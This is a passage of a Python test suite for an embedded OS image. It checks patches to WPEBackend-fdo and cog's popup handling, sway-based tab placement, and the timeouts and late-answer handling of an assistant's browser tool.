    if (osyr_lookalike('a') || osyr_lookalike(0x4E2D) || osyr_lookalike(0xC548)) { printf("too many\\n"); return 1; }
    printf("ok\\n");
    return 0;
}
""")
        p = subprocess.run([cc, "-Wall", "-Werror", "-o", os.path.join(t, "a"), os.path.join(t, "a.c")],
                           capture_output=True, text=True, timeout=60)
        r = subprocess.run([os.path.join(t, "a")], capture_output=True, text=True, timeout=60) if not p.returncode else p
        check("both copies of the list say the same on every code point, and hold the dot-like letters",
              p.returncode == 0 and r.stdout.strip() == "ok", p.stderr[-400:] + r.stdout[-300:])


def fdo_surface_feedback_patch():
    """WPEBackend-fdo's patch (20 Dec 2026): get_surface_feedback creates the object it is asked for. Without it Mesa's
    later destroy of that object was an "invalid object" protocol error that cut a web process from cog's display,
    seen when the engine used a process again after a cross-site navigation (osyr-hwtest's web-cross-site runs it on
    real hardware; QEMU has no GPU and never takes that path)."""
    d = os.path.join(ROOT, "board", "osyr", "patches", "wpebackend-fdo")
    names = sorted(os.listdir(d)) if os.path.isdir(d) else []
    check("one WPEBackend-fdo patch, applied by external.mk after Buildroot's",
          names == ["0001-linux-dmabuf-surface-feedback-object.patch"]
          and "WPEBACKEND_FDO_POST_PATCH_HOOKS += WPEBACKEND_FDO_OSYR_SURFACE_FEEDBACK" in open(
              os.path.join(ROOT, "external.mk")).read()
          and "board/osyr/patches/wpebackend-fdo \\*.patch" in open(os.path.join(ROOT, "external.mk")).read(), names)
    if not names:
        return
    patch = open(os.path.join(d, names[0])).read()
    files = [l for l in patch.split("\n") if l.startswith("+++ ")]
    check("the WPEBackend-fdo patch touches its linux-dmabuf server only",
          files == ["+++ b/src/linux-dmabuf/linux-dmabuf.cpp"], files)
    # The function as it is after the patch: its body creates the resource for the id it is given
    after = "\n".join(l[1:] for l in patch.split("\n") if l[:1] in (" ", "+") and not l.startswith("+++"))
    m = __import__("re").search(r"linux_dmabuf_get_surface_feedback\(struct wl_client \*client,[^)]*\)\s*\{(.*?)\n\}", after, __import__("re").S)
    check("get_surface_feedback creates the feedback object for its id (the default feedback), as "
          "get_default_feedback does", bool(m) and "linux_dmabuf_create_feedback(client, dmabuf_resource, "
          "dmabuf_feedback_id);" in m.group(1) and "wl_resource_create(client, &zwp_linux_dmabuf_feedback_v1_interface"
          in after, m.group(1) if m else after[-400:])


def cog_popup_patch(patch_path):
    """cog's third patch: a window a page's script opens (a sign-in popup) is a view of its own, related to its opener,
    on top in the same window. The engine is not here: what the patch says is read (the vm check browser-popup runs it
    in the image)."""
    patch = open(patch_path).read()
    added = "\n".join(l[1:] for l in patch.split("\n") if l.startswith("+") and not l.startswith("+++"))
    removed = "\n".join(l[1:] for l in patch.split("\n") if l.startswith("-") and not l.startswith("---"))
    check("the popup patch touches cog's launcher and its Wayland platform only",
          [l for l in patch.split("\n") if l.startswith("+++ ")]
          == ["+++ b/launcher/cog-launcher.c", "+++ b/platform/wayland/cog-platform-wl.c"])
    check("a popup is a view related to its opener (same session: window.opener works), with the opener's settings, "
          "content filters and policies", '"related-view", view' in added and "webkit_web_view_get_settings(view)" in added
          and "webkit_web_view_get_user_content_manager(view)" in added
          and "webkit_web_view_get_website_policies(view)" in added)
    check("no window without the person's click or key, at most 3, and a blocked one is not loaded in place either",
          added.count("webkit_navigation_action_is_user_gesture(action)") == 2
          and "#define COG_WL_MAX_PAGE_VIEWS 3" in added and "s_n_views >= G_N_ELEMENTS(s_views)" in added
          and added.count('g_signal_stop_emission_by_name(view, "create")') == 4)
    check("a link with target=_blank still loads in the page's own view",
          "WEBKIT_NAVIGATION_TYPE_LINK_CLICKED" in added and "webkit_web_view_load_request(view, request)" in added)
    check("a popup asks for nothing: every permission request of it is denied",
          '"permission-request", G_CALLBACK(on_page_view_permission_request)' in added
          and "webkit_permission_request_deny(request)" in added and "webkit_permission_request_allow" not in added)
    check("window.close(), Ctrl+W or closing the window take the popup away and show its opener; the launcher's "
          "fallback only runs after the platform", '"close", G_CALLBACK(on_page_view_close)' in added
          and added.count("close_top_page_view()") >= 2
          and 'g_signal_connect_after(web_view, "create"' in added
          and 'g_signal_connect(web_view, "create", G_CALLBACK(on_web_view_create), NULL);' in removed)
    check("keys, title and remote control follow the view on show",
          "COG_WL_PLATFORM(s_platform)->web_view = slot->web_view" in added
          and "osyr_update_title(slot->web_view)" in added and '"cog-view-on-show"' in added
          and "view_on_show(launcher)" in added)
    check("each view's buffers go back to its own exportable, freed only when WebKit and the compositor let go",
          "bd->slot->exportable" in added and "buffer->slot->exportable" in added
          and "!slot->backend_gone || slot->buffers > 0" in added)
    check("a link with target=_blank loads in place; a form with target=_blank takes the popup path (its POST "
          "arrives)", "if (type == WEBKIT_NAVIGATION_TYPE_LINK_CLICKED) {" in added
          and "WEBKIT_NAVIGATION_TYPE_FORM_SUBMITTED" not in added)
    check("a new view is hidden until it is put on show, and closed if it is not ready in a few seconds",
          "wpe_view_backend_remove_activity_state(slot->backend,\n" in added
          and "g_timeout_add_seconds(COG_WL_PAGE_VIEW_READY_SECONDS, on_page_view_ready_timeout" in added
          and "g_clear_handle_id(&slot->ready_timeout, g_source_remove);" in added)
    check("the first view closing itself ends the tab: popups closed, every pointer to it cleared, cog's shell does "
          "not drop it under the window", '"close", G_CALLBACK(on_first_view_close)' in added
          and 'g_signal_stop_emission_by_name(view, "close")' in added and "s_views[0]->web_view = NULL;" in added
          and 'g_object_set_data(G_OBJECT(view), "cog-view-on-show", NULL)' in added
          and "COG_WL_PLATFORM(s_platform)->web_view = NULL;" in added and "g_application_quit" in added)
    check("an address opened through cog's remote control closes the popups and loads in the tab's own view; back, "
          "forward and reload act on the view on show", '"cog-close-page-views"' in added
          and "close_page_views();" in added and added.count("view_on_show(launcher)") == 3)
    check("views are told when they are hidden (document.visibilityState is the truth the reader uses)",
          "wpe_view_backend_add_activity_state(slot->backend, wpe_view_activity_state_visible |" in added
          and "wpe_view_backend_remove_activity_state(old->backend," in added)
    check("a plain buffer while a view comes on show; back to the view shown last; DOM fullscreen only for the view "
          "on show; a blank popup says its opener's site", "attach_blank_buffer(slot);" in added
          and "s_views[j]->shown_seq > below->shown_seq" in added and "if (slot && slot != s_view_on_show)" in added
          and '"[%s, blank page]"' in added)


def sway_tabs():
    """20 Dec 2026, the owner's laptop, and the browser's own tab bar (docs/BROWSER-PLAN.md section 14). Workspace 2
    shows one tab; the others wait in sway's scratchpad. The tab the assistant reads is the tab on show whose window
    has the focus in sway, or had it last (the person changes tab with the bar, its keys or a click), never one in
    the scratchpad; a number is used only on the page of the tab last read; the tabs keep their numbers (the order
    they were opened); two opens with --new-tab at the same time both go in the list; an engine the list does not
    have is left alone. sway is played by a swaymsg that gives a made-up tree."""
    close_all()
    t = tempfile.mkdtemp(prefix="osyr-sway-", dir=HOME)
    tree, wsf, said = os.path.join(t, "tree.json"), os.path.join(t, "ws.json"), os.path.join(t, "said")
    with open(os.path.join(t, "swaymsg"), "w") as fh:
        fh.write(f"#!{sys.executable}\nimport sys\n"
                 f"if sys.argv[1:3] == ['-t', 'get_tree']:\n    sys.stdout.write(open({tree!r}).read())\n"
                 f"elif sys.argv[1:3] == ['-t', 'get_workspaces']:\n    sys.stdout.write(open({wsf!r}).read())\n"
                 f"elif sys.argv[1:3] == ['-t', 'get_outputs']:\n    sys.stdout.write('[]')\n"
                 f"else:\n    open({said!r}, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n")
    os.chmod(os.path.join(t, "swaymsg"), 0o755)
    old = {k: os.environ.get(k) for k in ("PATH", "SWAYSOCK", "XDG_RUNTIME_DIR")}
    os.environ.update(PATH=t + os.pathsep + os.environ["PATH"], SWAYSOCK=os.path.join(t, "sway.sock"))
    tabs_file = os.path.join(HOME, "falken", "browser", "tabs.json")
    spec = importlib.util.spec_from_file_location(
        "browser_app_sway", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)

    unit = {f"t{i}": 1000 + i for i in range(1, 10)}   # (engines' pids before the list of tabs exists)

    def pid_of(tab):
        try:
            return {t["id"]: t["pid"] for t in json.load(open(tabs_file))["tabs"]}.get(tab, 1000 + int(tab[1:]))
        except (OSError, ValueError):
            return 1000 + int(tab[1:])

    def window(tab, wid, floating=False, pid=None):
        return {"id": wid, "type": "floating_con" if floating else "con", "app_id": f"falken-browser.{tab}",
                "name": f"[shop.example] {tab}", "nodes": [], "floating_nodes": [], "focus": [],
                "pid": pid or pid_of(tab), "scratchpad_state": "fresh" if floating else "none"}

    def sway(shown, hidden, last=None, ws2_focused=False, elsewhere=(), scratch_focus_first=False, stranger=None):
        """Workspace 2 with the `shown` windows (`last` focused last), sway's scratchpad with the `hidden` ones, the
        chat on workspace 1 (its window has the focus unless workspace 2 does); ids 100 + the tab's number; the
        engines' pids those of the list of tabs. `stranger`: another program's window with that tab's application
        id, on workspace 2, focused last of all."""
        cid = lambda tab: 100 + int(tab[1:])  # noqa: E731
        last = last or (shown[0] if shown else None)
        extra = [window(stranger, 666, pid=424242)] if stranger else []
        ws2 = {"id": 12, "type": "workspace", "name": "2", "layout": "splith", "rect": {"width": 1280, "height": 752},
               "nodes": [window(b, cid(b)) for b in shown] + extra, "floating_nodes": [],
               "focus": ([666] if stranger else []) + ([cid(last)] if last else []) + [cid(b) for b in shown if b != last]}
        ws1 = {"id": 11, "type": "workspace", "name": "1", "nodes": [{"id": 50, "app_id": "foot", "nodes": [],
                                                                      "focus": []}],
               "floating_nodes": [], "focus": [50]}
        ws3 = {"id": 13, "type": "workspace", "name": "3", "nodes": [window(b, cid(b)) for b in elsewhere],
               "floating_nodes": [], "focus": [cid(b) for b in elsewhere]}
        scratch = {"id": 3, "type": "workspace", "name": "__i3_scratch", "nodes": [],
                   "floating_nodes": [window(b, cid(b), True) for b in hidden], "focus": [cid(b) for b in hidden]}
        i3 = {"id": 4, "type": "output", "name": "__i3", "nodes": [scratch], "focus": [3]}
        out = {"id": 2, "type": "output", "name": "HDMI-A-1", "nodes": [ws1, ws2, ws3],
               "focus": [12, 11, 13] if ws2_focused else [11, 12, 13]}
        with open(tree, "w") as fh:
            json.dump({"id": 1, "type": "root", "nodes": [i3, out] if scratch_focus_first else [out, i3],
                       "focus": [4, 2] if scratch_focus_first else [2, 4]}, fh)
        with open(wsf, "w") as fh:
            json.dump([{"name": "1", "focused": not ws2_focused, "visible": not ws2_focused},
                       {"name": "2", "focused": ws2_focused, "visible": ws2_focused}], fh)
        return {tab: cid(tab) for tab in list(shown) + list(hidden)}

    try:
        # The command that puts a tab on show (the same one the bar gives)
        def cmd(*a, **k):
            return app.show_command(json.load(open(tree)), json.load(open(wsf)), *a, pids=unit, **k)
        sway(["t2", "t1"], [], last="t2", ws2_focused=True)
        check("a new tab shown beside the one before: the one before goes to the scratchpad at workspace 2's size",
              cmd("t2", False) == "[con_id=101] floating enable, resize set width 1280 px height 752 px, move "
              "scratchpad; [con_id=102] focus", cmd("t2", False))
        sway(["t2"], ["t1"], ws2_focused=False)
        check("a switch from the chat goes to workspace 2, brings the tab from the scratchpad, tiles it, hides the "
              "other and gives it the focus", cmd("t1", True) == "workspace number 2; [con_id=101] move container to "
              "workspace number 2; [con_id=101] floating disable; [con_id=102] floating enable, resize set width "
              "1280 px height 752 px, move scratchpad; [con_id=101] focus", cmd("t1", True))
        check("without switch the person stays where they are (a close from the chat)",
              cmd("t1", False) == "[con_id=101] move container to workspace number 2; [con_id=101] floating disable; "
              "[con_id=102] floating enable, resize set width 1280 px height 752 px, move scratchpad", cmd("t1", False))
        check("the tab already alone on show: nothing to do", cmd("t2", False) == "", cmd("t2", False))
        sway(["t2"], ["t1"], elsewhere=["t3"])
        check("a window the person moved to another workspace is left there (not a tab of workspace 2)",
              cmd("t3", True) is None and "t3" not in app.tab_windows(json.load(open(tree)), unit)[0])
        sway(["t2"], ["t1"], scratch_focus_first=True)
        check("the tab on show is never one in the scratchpad, even when sway lists the scratchpad's focus first",
              (app.sway_windows(unit) or [None, None])[1] == "t2", app.sway_windows(unit))
        # Another program (the box can reach the Wayland socket) opens a window with a tab's application id
        sway(["t2"], ["t1"], ws2_focused=True, stranger="t1")
        check("a window with a tab's id but not its engine's pid is not a tab: not on show, not focused as one, never "
              "moved or hidden by the browser", (app.sway_windows(unit) or [None, None])[1] == "t2"
              and app.tab_windows(json.load(open(tree)), unit)[0]["t1"]["con"] == 101
              and "666" not in (cmd("t1", True) or "") and "666" not in (cmd("t2", True) or ""),
              (app.sway_windows(unit), cmd("t1", True)))
        check("without the list's pids nothing is a tab", app.tab_windows(json.load(open(tree)), {})[0] == {}
              and app.sway_windows({}) is None)
        os.environ["XDG_RUNTIME_DIR"] = HOME
        os.makedirs(os.path.join(HOME, "falken", "browser-bar"), mode=0o700, exist_ok=True)
        for name in ("t4", "x"):
            open(os.path.join(HOME, "falken", "browser-bar", name), "w").close()
        app.bar_file("t4")
        app.bar_file("../browser-bar/x")
        check("closing a tab takes its bar file away, and only a t<N> name",
              sorted(os.listdir(os.path.join(HOME, "falken", "browser-bar"))) == ["x"])
        os.environ["XDG_RUNTIME_DIR"] = old["XDG_RUNTIME_DIR"] or HOME

        with open(tree, "w") as fh:
            fh.write("{}")   # (no window yet)
        with open(wsf, "w") as fh:
            fh.write("[]")
        t0 = time.monotonic()
        a = osyr("browser", "open", "shop.example", "--new-tab")
        b = osyr("browser", "open", "duckduckgo.com", "--new-tab")
        ids = [x["id"] for x in json.load(open(tabs_file))["tabs"]]
        check("two tabs, the second current; a window that does not come is waited for a few seconds only",
              a.get("ok") and b.get("ok") and len(ids) == 2 and json.load(open(tabs_file))["current"] == ids[1]
              and time.monotonic() - t0 < 60, (a, b, ids))
        check("no layout command any more (no 'tabbed')", not any("tabbed" in x for x in lines_of(said)),
              lines_of(said))
        st = json.load(open(tabs_file))
        check("a window that did not come within the wait is still to be placed when it comes, for a while only "
              "(a time of the boot clock)", all(0 < x.get("place_by", 0) - app.boot_clock() <= app.PLACE_LATE
                                                for x in st["tabs"]), st)
        # 20 Dec 2026, the vm without KVM: the first engine's window came 30 s after the open and stayed where it
        # opened. The watcher start_tab left places it when it comes, with no command of the browser meanwhile; never
        # moving the person nor taking the focus. Here the other tab is on show (sway says so; the list's current
        # is the late one): the late window goes to the scratchpad
        cid1 = 100 + int(ids[1][1:])
        n_before = len(lines_of(said))
        sway([ids[0]], [], elsewhere=[ids[1]])
        t_end = time.monotonic() + 15
        while time.monotonic() < t_end and any("place_by" in x for x in json.load(open(tabs_file))["tabs"]):
            time.sleep(0.2)
        left = [x["id"] for x in json.load(open(tabs_file))["tabs"] if "place_by" in x]
        by_watcher = lines_of(said)[n_before:]
        engine_log = os.path.join(os.environ.get("FALKEN_STATE") or os.path.join(
            os.environ.get("XDG_STATE_HOME") or os.path.expanduser("~/.local/state"), "falken"), "browser-engine.err")
        logged = open(engine_log).read() if os.path.exists(engine_log) else ""
        n_said = len(lines_of(said))
        r = osyr("browser", "tabs")
        again = lines_of(said)[n_said:]
        check("a window that came late, another tab on show in sway: the watcher alone puts it in the scratchpad (no "
              "switch, no focus), says so in the engine's log, then waits no more", r.get("ok") and not left
              and by_watcher == [f"[con_id={cid1}] floating enable, resize set width 1280 px height 752 px, move "
                                 "scratchpad"] and not again
              and "a new tab's window came late: placed (scratchpad)" in logged, (by_watcher, again, left, logged[-300:]))
        # One watcher at a time: with another holding place.lock, a second one ends at once and leaves the marks
        st = json.load(open(tabs_file))
        st["tabs"][0]["place_by"] = app.boot_clock() + 60
        json.dump(st, open(tabs_file, "w"))
        import fcntl
        lk = os.open(os.path.join(app.runtime_dir(), "place.lock"), os.O_RDWR | os.O_CREAT, 0o600)
        fcntl.flock(lk, fcntl.LOCK_EX)
        t1 = time.monotonic()
        app.place_waiting()
        check("one watcher at a time: a second one, the first running, ends at once and leaves the tabs to it",
              time.monotonic() - t1 < 1 and "place_by" in json.load(open(tabs_file))["tabs"][0])
        fcntl.flock(lk, fcntl.LOCK_UN)
        os.close(lk)
        # No tab on show: it goes on show on workspace 2, the person staying where they are, the focus not taken
        st = json.load(open(tabs_file))
        for x in st["tabs"]:
            x["place_by"] = app.boot_clock() + 60
        json.dump(st, open(tabs_file, "w"))
        sway([], [ids[0]], elsewhere=[ids[1]])
        n_said = len(lines_of(said))
        app.place_late(st)
        new = lines_of(said)[n_said:]
        check("a window that came late, no tab on show: moved to workspace 2, the person not moved, no focus",
              new == [f"[con_id={cid1}] move container to workspace number 2"] and not any("place_by" in x
                                                                                          for x in st["tabs"]), new)
        st["tabs"][0]["place_by"] = app.boot_clock() - 1
        n_said = len(lines_of(said))
        app.place_late(st)
        check("its time over, a late window is left where it is", lines_of(said)[n_said:] == []
              and "place_by" not in st["tabs"][0], lines_of(said)[n_said:])
        json.dump({k: v for k, v in st.items()}, open(tabs_file, "w"))
        sway([ids[0]], [], elsewhere=[ids[1]])
        n_said = len(lines_of(said))
        placed = app.place_new_tab(ids[1], pid_of(ids[1]))
        stranger = app.place_new_tab(ids[1], 424242)
        new = lines_of(said)[n_said:]
        check("a new tab's window is moved to workspace 2 by the application, found by its engine's pid; a window of "
              "another pid is not", placed and not stranger and new[:1] == [f"[con_id={cid1}] move "
                                                                            "container to workspace number 2"], new)
        sway([ids[0]], [ids[1]])
        r = osyr("browser", "read")
        check("the person changed tab with the bar: read reads the tab on show, not the one in the scratchpad",
              r.get("ok") and r["data"]["title"] == "Shop", r)
        r = osyr("browser", "tabs")
        check("the tabs keep the numbers they had (the order they were opened), the one on show current",
              r.get("ok") and [x["title"] for x in r["data"]["tabs"]] == ["Shop", "DuckDuckGo"]
              and [x["current"] for x in r["data"]["tabs"]] == [True, False]
              and all(list(x) == ["tab", "title", "site", "url", "current"] for x in r["data"]["tabs"]), r)
        sway([ids[1]], [ids[0]])
        before = len(lines(os.environ["FAKE_SENT"]))
        r = osyr("browser", "fill", "1", "shoes")
        check("the person went to a tab the assistant has not read: a number is refused with the page's own answer "
              "for a page that changed (the same code and words), and nothing is written",
              r.get("ok") is False and r.get("code") == "NO_SUCH_ITEM"
              and r.get("hint") == "The page changed: browser.read numbers them again." and not r.get("data")
              and "'The page changed: browser.read numbers them again.'" in open(os.path.join(EXT, "src",
                                                                                              "reader.js")).read()
              and len(lines(os.environ["FAKE_SENT"])) == before, r)
        for c in (("press", "4"), ("follow", "1")):
            r = osyr("browser", *c)
            check(f"and so is {c[0]} by number", r.get("code") == "NO_SUCH_ITEM", r)
        r = osyr("browser", "read")
        r2 = osyr("browser", "follow", "1")
        check("after a read of that tab its numbers are used", r.get("ok") and r["data"]["title"] == "DuckDuckGo"
              and r2.get("code") != "NO_SUCH_ITEM", (r, r2))
        sway([ids[0]], [ids[1]])
        osyr("browser", "read")
        n_said = len(lines_of(said))
        r = osyr("browser", "tabs", "--switch", "2")
        new = lines_of(said)[n_said:]
        check("switch takes the tab's number: workspace 2, the tab from the scratchpad, the other one hidden, focus",
              r.get("ok") and json.load(open(tabs_file))["current"] == ids[1] and len(new) == 1
              and new[0].startswith("workspace number 2; [con_id=102] move container to workspace number 2; "
                                    "[con_id=102] floating disable; [con_id=101] floating enable")
              and new[0].endswith("[con_id=102] focus"), (r, new))
        sway([ids[1]], [ids[0]])
        c = osyr("browser", "open", "shop.example/cart", "--new-tab")
        r = osyr("browser", "read")
        check("a tab just opened, its window not there yet, stays the current one",
              c.get("ok") and r.get("ok") and r["data"]["title"] == c["data"]["title"] != "DuckDuckGo", (c, r))
        sway([ids[0]], [ids[1]])
        r = osyr("browser", "read")
        check("with no sway window of the current tab, sway's focus does not take it away",
              r.get("ok") and r["data"]["title"] == c["data"]["title"], r)
        cur = json.load(open(tabs_file))["current"]
        sway([cur], [ids[0], ids[1]])
        n_said = len(lines_of(said))
        r = osyr("browser", "tabs", "--close", "3")
        new = lines_of(said)[n_said:]
        check("closing the tab on show from the chat: the tab that is current now comes on show, the person stays "
              "where they are (no workspace switch, no focus taken)", r.get("ok") and r["data"]["tabs"][-1]["current"]
              and new and not new[-1].startswith("workspace number") and "focus" not in new[-1]
              and f"[con_id={100 + int(ids[1][1:])}] move container to workspace number 2" in new[-1], (r, new))
    finally:
        os.environ.update({k: v for k, v in old.items() if v is not None})
        for k, v in old.items():
            if v is None:
                os.environ.pop(k, None)
    close_all()
    env = dict(os.environ, PYTHONPATH=LIB)
    procs = [subprocess.Popen([sys.executable, "-B", "-m", "osyr.cli", "browser", "open", u, "--new-tab", "--json"],
                              stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, env=env)
             for u in ("shop.example", "duckduckgo.com", "shop.example/cart", "shop.example/login")]
    outs = [json.loads(p.communicate(timeout=120)[0].strip().splitlines()[-1]) for p in procs]
    st = json.load(open(tabs_file))
    mine = running_engines()
    check("four opens with --new-tab at the same time: all open, four tabs, each engine in the list",
          all(o.get("ok") for o in outs) and len({x["id"] for x in st["tabs"]}) == 4 == len(st["tabs"])
          and sorted(mine) == sorted(x["pid"] for x in st["tabs"]), (outs, st, mine))
    other = subprocess.Popen([sys.executable, FAKE, "--gapplication-app-id=falken-browser.t77", "https://shop.example/"],
                             env=dict(os.environ, FALKEN_BROWSER_TAB="t77"), start_new_session=True,
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    r = osyr("browser", "tabs")
    check("an engine the list does not have is not taken in, nor ended (the person closes its window)",
          r.get("ok") and len(r["data"]["tabs"]) == 4 and other.poll() is None
          and not any(x["id"] == "t77" for x in json.load(open(tabs_file))["tabs"]), r)
    os.killpg(other.pid, signal.SIGKILL)
    other.wait(timeout=10)
    close_all()


def lines_of(path):
    try:
        with open(path) as fh:
            return fh.read().splitlines()
    except OSError:
        return []


def running_engines():
    """The pids of the stand-in engines (cog) that run."""
    found = []
    for name in os.listdir("/proc"):
        try:
            words = open(f"/proc/{name}/cmdline", "rb").read().split(b"\0")
        except OSError:
            continue
        try:
            if (any(w.endswith(b"browser_fake.py") for w in words[:2])
                    and any(w.startswith(b"--gapplication-app-id=falken-browser.") for w in words)
                    and open(f"/proc/{name}/stat").read().rsplit(")", 1)[1].split()[0] != "Z"
                    and HOME.encode() in open(f"/proc/{name}/environ", "rb").read()):
                found.append(int(name))
        except OSError:
            continue
    return found


def late_answers():
    """A page kept busy by its own script answers late: the link keeps it and lets the late answer go before the next
    one (20 Dec 2026: it was closed at the first late answer, linked again, was late again: aws.amazon.com on the
    owner's 2014 laptop was never read)."""
    import socket as socket_mod
    import threading
    spec = importlib.util.spec_from_file_location(
        "browser_link_late", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_link.py"))
    link = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(link)
    ours, theirs = socket_mod.socketpair()

    def page():   # answers each line in order, the first one late
        f = theirs.makefile("rb")
        for i, line in enumerate(f):
            if i == 0:
                time.sleep(0.6)
            theirs.sendall(json.dumps({"ok": True, "n": json.loads(line)["n"]}).encode() + b"\n")

    threading.Thread(target=page, daemon=True).start()
    p = link.Page(ours, os.getpid(), 0, 1)
    try:
        p.ask({"op": "hello", "n": 1}, 0.2)
        first = "answered"
    except socket_mod.timeout:
        first = "late"
    time.sleep(0.6)
    second = p.ask({"op": "hello", "n": 2}, 2)
    third = p.ask({"op": "hello", "n": 3}, 2)
    check("a late answer is let go and the next request gets its own", first == "late" and second == {"ok": True, "n": 2}
          and third == {"ok": True, "n": 3} and p.owed == 0, (first, second, third, p.owed))
    p.lock.acquire()   # (another request in flight)
    try:
        p.ask({"op": "hello", "n": 4}, 0.2)
        waited = "sent"
    except socket_mod.timeout:
        waited = "not sent"
    finally:
        p.lock.release()
    fourth = p.ask({"op": "hello", "n": 5}, 2)
    check("a request that waits its turn past its time is not sent and owes nothing (the page is kept)",
          waited == "not sent" and fourth == {"ok": True, "n": 5} and p.owed == 0, (waited, fourth, p.owed))
    src = open(os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_link.py")).read()
    check("the link keeps a page that answered late (closes it when it owes too many)",
          "if not isinstance(e, socket.timeout) or p.owed > OWED_MAX:" in src)
    ours.close()
    theirs.close()
    js = open(os.path.join(EXT, "src", "reader.js")).read()
    ext = open(os.path.join(EXT, "src", "extension.c")).read()
    # (20 Dec 2026, review: the engine's address of a page is the address on its way, or one that failed or was
    # stopped, not the document's: an about:blank a page wrote a form into, then sent to bank.example, would have said
    # bank.example. An error page says about:blank until the extension can tell cog's error document apart for sure)
    check("the page's address is always the document's own (never the engine's active address)",
          "webkit_web_page_get_uri" not in ext and "__falkenPageUri" not in js
          and js.count("url: location.href") == 4)


def on_show_choice():
    """Which page of a tab is on show: the one the engine says is visible first (a popup on top; its opener under it,
    hidden, even when it reloaded later and has the newer stamp), then the one not hidden, then the newest."""
    import importlib.util
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    spec = importlib.util.spec_from_file_location(
        "browser_app_choice", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)
    hellos = {"opener": {"ok": True, "hidden": True, "shown": False, "stamp": 300},
              "popup": {"ok": True, "hidden": False, "shown": True, "stamp": 200},
              "back": {"ok": True, "hidden": True, "stamp": 100}}
    app.page_keys = lambda tab: list(hellos)
    app.ask = lambda p, req, timeout=None: hellos[p]
    check("the page on show is the popup, though its opener reloaded under it later",
          app.pages("t1")[0][0] == "popup", app.pages("t1"))
    hellos["opener"] = {"ok": True, "hidden": False, "shown": True, "stamp": 400}
    del hellos["popup"]
    check("when the popup is gone the opener is on show again", app.pages("t1")[0][0] == "opener")
    hellos.update(old={"ok": True, "hidden": False, "stamp": 500})
    check("a page of an older extension (no 'shown') still counts by hidden and stamp",
          app.pages("t1")[0][0] == "old")


def call_deadline():
    """One tool call of the browser answers inside the host's limit for a request (26 Dec 2026: a slow window, then a
    slow page and a slow reader, added up to "the application did not answer within 30 s"). The application in this
    process, its waits' total made short; the stand-in engine's reader does not answer (FAKE_SILENT_OPS) and sway
    never shows the window."""
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken"),
                    os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    from falken import mcp
    import inspect

    def load():
        spec = importlib.util.spec_from_file_location(
            "browser_app_deadline", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
        app = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(app)
        app.sway_ready = lambda: True
        app.sway_get = lambda kind: {} if kind == "get_tree" else []   # (the window never shows)
        app.watched = []
        app.watch_placing = lambda: app.watched.append(1)
        return app

    host = inspect.signature(mcp.Client).parameters["timeout"].default
    app = load()
    check("one call's waits end well inside the host's limit for a request", app.CALL_WAIT <= host - 5,
          (app.CALL_WAIT, host))
    check("outside a tool call a wait is whole", app.left(20) == 20 and app.left(20, 5) == 20)

    def timed(fn, *a, **kw):
        t0 = time.monotonic()
        r = fn(*a, **kw)
        return r, time.monotonic() - t0

    def silent(ops, fn, *a, **kw):
        os.environ["FAKE_SILENT_OPS"] = ops
        try:
            return timed(fn, *a, **kw)
        finally:
            del os.environ["FAKE_SILENT_OPS"]

    for what, ops in (("a slow window and a silent reader", "read"), ("a page that says nothing at all", "hello")):
        close_all()
        app = load()
        app.CALL_WAIT, app.READ_KEEP, app.WINDOW_WAIT = 4, 1, 2
        r, took = silent(ops, app.open_, "https://shop.example/", new_tab=True)
        check(f"open in a new tab, {what}: PAGE_NOT_READY before the call's time is over", r.code == "PAGE_NOT_READY"
              and took < 6 and app.watched == [1] and not app._CALL, (r.code, r.hint, took, app.watched))

    close_all()
    app = load()
    app.ASK_WAIT, app.WINDOW_WAIT, app.ENGINE_WAIT = 1, 1, 1
    r, took = silent("read", app.open_, "https://shop.example/", new_tab=True)
    check("a reader slower than one answer's time, after an open: PAGE_NOT_READY (read again)",
          r.code == "PAGE_NOT_READY" and "browser.read" in r.hint, (r.code, r.hint, took))
    real = app.read_page

    def unread(tab=None, more=False):
        raise app.BrowserError("PAGE_NOT_ANSWERING", "The page does not answer.", {"error": "late"})
    app.read_page = unread
    r, took = timed(app.read)
    app.read_page = real
    check("browser.read itself says what it said before", r.code == "PAGE_NOT_ANSWERING", (r.code, r.hint))
    app.CALL_WAIT = 3
    app.ASK_WAIT = 5
    r, took = timed(app.tabs)
    check("the list of tabs answers in time too", r.ok and took < 5, (r.code, took))
    for t in app.load_tabs()["tabs"]:
        app.end_engine(t["pid"])
    r, took = timed(app.read)
    check("an engine that ended is still said as before", r.code == "BROWSER_NOT_OPEN", (r.code, r.hint, took))

    close_all()
    app = load()
    app.WINDOW_WAIT, app.ENGINE_WAIT = 1, 1
    r, took = timed(app.open_, "https://shop.example/", new_tab=True)
    check("and a page that answers opens as before", r.ok and r.data["title"] == "Shop", (r.code, r.hint, took))
    r, took = silent("", app.follow, 1)
    check("and a link is followed as before", r.ok and r.data["title"] == "Sign in", (r.code, r.hint, took))
    close_all()


def call_deadline_acts():
    """What the deadline must never do (26 Dec 2026, review): send what it cannot wait for, answer ok about the page
    before, hide a dead engine, take cog for a browser it did not hear of, or call a slow link not installed. Time
    already used is made by moving the call's end."""
    spec = importlib.util.spec_from_file_location(
        "browser_app_acts", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)

    @contextlib.contextmanager
    def used(seconds):
        app._CALL.append({"until": time.monotonic() + app.CALL_WAIT - seconds})
        try:
            yield
        finally:
            app._CALL.clear()

    def code(fn, *a, **kw):
        try:
